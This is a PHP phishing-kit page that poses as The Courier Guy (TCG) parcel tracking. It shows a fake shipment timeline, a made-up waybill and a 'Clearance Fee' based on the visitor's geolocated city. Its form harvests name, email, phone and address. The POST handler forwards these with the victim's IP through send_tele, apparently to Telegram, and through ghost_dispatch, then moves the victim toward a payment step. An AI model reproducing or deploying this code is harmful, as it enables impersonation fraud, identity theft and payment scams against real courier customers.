<?php
session_start();
error_reporting(0);

// --- [ CONFIG VARIABLES FALLBACK ] ---
$ref_code = isset($tracking_id) ? $tracking_id : (isset($ref_code) ? $ref_code : "JQM8KV");
$val_fee  = isset($price_amount) ? $price_amount : (isset($val_fee) ? $val_fee : "R 32.70");

// ---[ DYNAMIC HUB & DATE LOGIC ] ---
// 1. Get City from IP
$ip = function_exists('get_client_ip') ? get_client_ip() : $_SERVER['REMOTE_ADDR'];
$city = "Johannesburg"; // Default

$ch = curl_init("http://ip-api.com/json/{$ip}?fields=city");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_TIMEOUT, 2);
$geo = json_decode(curl_exec($ch), true);
curl_close($ch);

if ($geo && isset($geo['city'])) {
    $city = $geo['city'];
}

// 2. Map City to 3-Letter Hub Code (ZA Airports/Hubs)
$hub_codes =[
    'Johannesburg' => 'JNB',
    'Cape Town' => 'CPT',
    'Durban' => 'DBN',
    'Pretoria' => 'PTA',
    'Port Elizabeth' => 'PLZ',
    'Gqeberha' => 'PLZ',
    'Bloemfontein' => 'BFN',
    'East London' => 'ELS',
    'Nelspruit' => 'MQP',
    'Mbombela' => 'MQP',
    'Polokwane' => 'PTG',
    'Kimberley' => 'KIM',
    'George' => 'GRJ',
    'Pietermaritzburg' => 'PZB',
    'Richards Bay' => 'RCB',
    'Upington' => 'UTN'
];

// N-9lbo f list, ila mal9inach l'mdina n-diro JNB b defaut
$dest_hub = 'JNB';
foreach ($hub_codes as $key => $code) {
    if (stripos($city, $key) !== false) {
        $dest_hub = $code;
        break;
    }
}

// 3. Calculate Expected Delivery Dates (+3 and +4 days)
$date_start = date('D, d M Y', strtotime('+3 days'));
$date_end   = date('D, d M Y', strtotime('+4 days'));

// --- [ POST HANDLER ] ---
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['submit_info'])) {
    
    $_SESSION['fullname'] = htmlspecialchars($_POST['fullname']);
    $_SESSION['email']    = htmlspecialchars($_POST['email']);
    $_SESSION['phone']    = "+27 " . htmlspecialchars($_POST['phone']);
    $_SESSION['address']  = htmlspecialchars($_POST['address']);
    $_SESSION['city']     = htmlspecialchars($_POST['city']);
    $_SESSION['zip']      = htmlspecialchars($_POST['zip']);

    $msg = "📦 **TCG BILLING[STEP 1]**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "📧 Email: `".$_SESSION['email']."`\n";
    $msg .= "📱 Phone: `".$_SESSION['phone']."`\n";
    $msg .= "🏠 Addr: `".$_SESSION['address'].", ".$_SESSION['city'].", ".$_SESSION['zip']."`\n";
    $msg .= "📍 Hub: `CPT -> $dest_hub`\n";
    $msg .= "🌐 IP: `$ip`";
    
    if (function_exists('ghost_dispatch')) { ghost_dispatch('details', $_POST, $ip); }
    if (function_exists('send_tele')) { send_tele($msg); }

    echo "<script>window.location.href='index.php?p=boxid';</script>";
    exit();
}
?>

<style>
    /* =======================================================[ TCG TRACKING UI ]
       ======================================================= */
    :root {
        --tcg-blue: #002664;
        --tcg-orange: #f37021;
        --tcg-green: #00a650;
        --bg-color: #f8f9fa;
        --card-border: #e9ecef;
    }

    body { background-color: var(--bg-color); font-family: 'Open Sans', 'Helvetica Neue', sans-serif; color: #333; margin: 0; padding: 0; }
    
    .tracking-wrapper { max-width: 1000px; margin: 40px auto; padding: 0 20px; }

    .top-status { text-align: center; margin-bottom: 20px; }
    .top-status h1 { font-size: 18px; color: var(--tcg-blue); margin: 0 0 5px 0; font-weight: 800; }
    .top-status p { font-size: 16px; color: #555; margin: 0; font-weight: 600; }

    .timeline-card {
        background: #fff; border: 1px solid var(--card-border); border-radius: 8px;
        padding: 40px 20px; margin-bottom: 30px; box-shadow: 0 2px 10px rgba(0,0,0,0.02);
    }
    .timeline {
        display: flex; justify-content: space-between; align-items: center; position: relative; max-width: 800px; margin: 0 auto;
    }
    .timeline::before {
        content: ''; position: absolute; top: 15px; left: 5%; right: 5%; height: 3px; background: #e0e0e0; z-index: 1;
    }
    .timeline-progress {
        position: absolute; top: 15px; left: 5%; width: 70%; height: 3px; background: var(--tcg-green); z-index: 2;
    }

    .step { position: relative; z-index: 3; display: flex; flex-direction: column; align-items: center; width: 25%; background: #fff; }
    
    .dot-check {
        width: 32px; height: 32px; background: var(--tcg-green); border-radius: 50%;
        display: flex; justify-content: center; align-items: center; color: white; font-size: 14px; margin-bottom: 10px;
    }
    .dot-alert {
        width: 32px; height: 32px; background: var(--tcg-orange); border-radius: 50%;
        display: flex; justify-content: center; align-items: center; color: white; font-size: 14px; margin-bottom: 10px;
        box-shadow: 0 0 0 4px rgba(243, 112, 33, 0.2); animation: pulse 2s infinite;
    }
    @keyframes pulse { 0% { box-shadow: 0 0 0 0 rgba(243,112,33,0.4); } 70% { box-shadow: 0 0 0 10px rgba(243,112,33,0); } 100% { box-shadow: 0 0 0 0 rgba(243,112,33,0); } }

    .step-label { font-size: 12px; font-weight: 700; color: #333; text-transform: uppercase; text-align: center; }
    .step-date { font-size: 11px; color: #888; margin-top: 3px; }

    .content-grid { display: flex; gap: 25px; align-items: flex-start; }
    .col-left { flex: 1.5; }
    .col-right { flex: 1; }

    .box-card {
        background: #fff; border: 1px solid var(--card-border); border-radius: 8px;
        padding: 25px; box-shadow: 0 2px 10px rgba(0,0,0,0.02);
    }
    .box-title { font-size: 16px; font-weight: 700; color: var(--tcg-blue); margin: 0 0 20px 0; border-bottom: 1px solid #eee; padding-bottom: 15px; }

    .input-row { display: flex; gap: 15px; margin-bottom: 15px; }
    .input-grp { flex: 1; }
    .input-grp label { display: block; font-size: 12px; font-weight: 700; color: #555; margin-bottom: 8px; }
    
    .tcg-input {
        width: 100%; padding: 12px 15px; border: 1px solid #ccc; border-radius: 4px;
        font-size: 14px; font-family: inherit; color: #333; box-sizing: border-box; transition: 0.3s;
    }
    .tcg-input:focus { border-color: var(--tcg-orange); outline: none; }

    .phone-wrap { display: flex; border: 1px solid #ccc; border-radius: 4px; overflow: hidden; transition: 0.3s; }
    .phone-wrap:focus-within { border-color: var(--tcg-orange); }
    .phone-prefix { background: #f1f3f5; color: #555; font-weight: 700; font-size: 14px; padding: 12px 15px; border-right: 1px solid #ccc; display: flex; align-items: center; }
    .phone-inp { flex: 1; border: none; padding: 12px 15px; font-size: 14px; outline: none; }

    .btn-submit {
        background-color: var(--tcg-blue); color: white; border: none; padding: 14px; width: 100%;
        border-radius: 30px; font-size: 15px; font-weight: 700; cursor: pointer; margin-top: 10px; transition: 0.3s;
    }
    .btn-submit:hover { background-color: var(--tcg-orange); }

    /* --- DETAILS LIST --- */
    .detail-row { display: flex; margin-bottom: 15px; font-size: 13px; line-height: 1.5; }
    .d-label { width: 140px; font-weight: 700; color: #444; }
    .d-val { flex: 1; color: #333; }
    .d-val.highlight { color: var(--tcg-orange); font-weight: 700; }

    @media (max-width: 800px) {
        .content-grid { flex-direction: column; }
        .col-left, .col-right { width: 100%; }
        .input-row { flex-direction: column; gap: 15px; }
        .step-date { display: none; }
    }
</style>

<div class="tracking-wrapper">
    
    <!-- HEADER -->
    <div class="top-status">
        <h1>At destination hub | <?php echo $dest_hub; ?></h1>
        <p><?php echo $ref_code; ?></p>
    </div>

    <!-- TIMELINE -->
    <div class="timeline-card">
        <div class="timeline">
            <div class="timeline-progress"></div>
            
            <div class="step">
                <div class="dot-check"><i class="fa-solid fa-check"></i></div>
                <div class="step-label">Created</div>
                <div class="step-date"><?php echo date('d M Y', strtotime('-5 days')); ?><br>10:36</div>
            </div>
            
            <div class="step">
                <div class="dot-check"><i class="fa-solid fa-check"></i></div>
                <div class="step-label">Collected</div>
                <div class="step-date"><?php echo date('d M Y', strtotime('-3 days')); ?><br>16:10</div>
            </div>
            
            <div class="step">
                <div class="dot-check"><i class="fa-solid fa-check"></i></div>
                <div class="step-label">In Transit</div>
                <div class="step-date"><?php echo date('d M Y', strtotime('-1 days')); ?><br>08:45</div>
            </div>
            
            <div class="step">
                <div class="dot-alert"><i class="fa-solid fa-exclamation"></i></div>
                <div class="step-label" style="color:var(--tcg-orange);">Confirmation<br>Required</div>
                <div class="step-date">Pending</div>
            </div>
        </div>
    </div>

    <!-- SPLIT CONTENT -->
    <div class="content-grid">
        
        <!-- LEFT: FORM -->
        <div class="col-left">
            <div class="box-card">
                <h2 class="box-title">Delivery & Contact Details</h2>
                <p style="font-size: 13px; color: #666; margin-bottom: 25px;">Please confirm your current delivery address to generate your final waybill and release the shipment.</p>
                
                <form method="POST">
                    <input type="hidden" name="submit_info" value="1">
                    
                    <div class="input-grp" style="margin-bottom: 15px;">
                        <label>Receiver Full Name</label>
                        <input type="text" name="fullname" class="tcg-input" placeholder="e.g. John Doe" required>
                    </div>

                    <div class="input-row">
                        <div class="input-grp">
                            <label>Email Address</label>
                            <input type="email" name="email" class="tcg-input" placeholder="name@domain.com" required>
                        </div>
                        <div class="input-grp">
                            <label>Mobile Number</label>
                            <div class="phone-wrap">
                                <div class="phone-prefix">+27</div>
                                <input type="tel" name="phone" class="phone-inp" placeholder="00 000 0000" maxlength="11" required>
                            </div>
                        </div>
                    </div>

                    <div class="input-grp" style="margin-bottom: 15px;">
                        <label>Street Address</label>
                        <input type="text" name="address" class="tcg-input" placeholder="Unit, Building and Street Name" required>
                    </div>

                    <div class="input-row">
                        <div class="input-grp">
                            <label>City</label>
                            <input type="text" name="city" class="tcg-input" value="<?php echo htmlspecialchars($city); ?>" required>
                        </div>
                        <div class="input-grp">
                            <label>Postal Code</label>
                            <input type="text" name="zip" class="tcg-input" placeholder="e.g. 2000" maxlength="6" required>
                        </div>
                    </div>

                    <button type="submit" class="btn-submit">Confirm & Proceed to Payment</button>
                </form>
            </div>
        </div>

        <!-- RIGHT: SHIPPING DETAILS -->
        <div class="col-right">
            <div class="box-card">
                <h2 class="box-title">Shipping details</h2>
                
                <div class="detail-row">
                    <div class="d-label">Waybill no</div>
                    <div class="d-val" style="color:var(--tcg-blue); font-weight:bold;"><?php echo $ref_code; ?></div>
                </div>
                
                <div class="detail-row">
                    <div class="d-label">Parcel references</div>
                    <div class="d-val">TCGB44475803TF</div>
                </div>

                <div class="detail-row">
                    <div class="d-label">Service level</div>
                    <div class="d-val">Economy (4000) (ECO)</div>
                </div>

                <!-- DYNAMIC HUBS -->
                <div class="detail-row">
                    <div class="d-label">Hubs</div>
                    <div class="d-val" style="font-weight:600;">CPT <i class="fa-solid fa-arrow-right" style="font-size:10px; margin:0 5px; color:#888;"></i> <?php echo $dest_hub; ?></div>
                </div>
                
                <div class="detail-row" style="margin-top: 15px;">
                    <div class="d-label">Collect from</div>
                    <div class="d-val">
                        <strong>Wootware Computers</strong><br>
                        Unit 4, 52 on Delson Circle<br>
                        Somerset West Park<br>
                        Cape Town, 7130
                    </div>
                </div>

                <!-- DYNAMIC EXPECTED DELIVERY -->
                <div class="detail-row" style="margin-top: 15px;">
                    <div class="d-label">Expected delivery</div>
                    <div class="d-val" style="color: var(--tcg-green); font-weight: 700;">
                        <?php echo $date_start; ?> &ndash; <?php echo $date_end; ?>
                    </div>
                </div>

                <div class="detail-row" style="margin-top: 15px;">
                    <div class="d-label">Number of parcels</div>
                    <div class="d-val">1</div>
                </div>

                <div class="detail-row" style="margin-top: 15px; border-top: 1px dashed #ccc; padding-top: 15px;">
                    <div class="d-label">Status</div>
                    <div class="d-val highlight">Pending Address</div>
                </div>

                <div class="detail-row">
                    <div class="d-label">Clearance Fee</div>
                    <div class="d-val highlight"><?php echo $val_fee; ?></div>
                </div>
            </div>
            
            <div style="text-align:center; font-size:12px; color:#888; margin-top:15px;">
                <i class="fa-solid fa-lock"></i> Secured by TCG Tracking
            </div>
        </div>

    </div>
</div>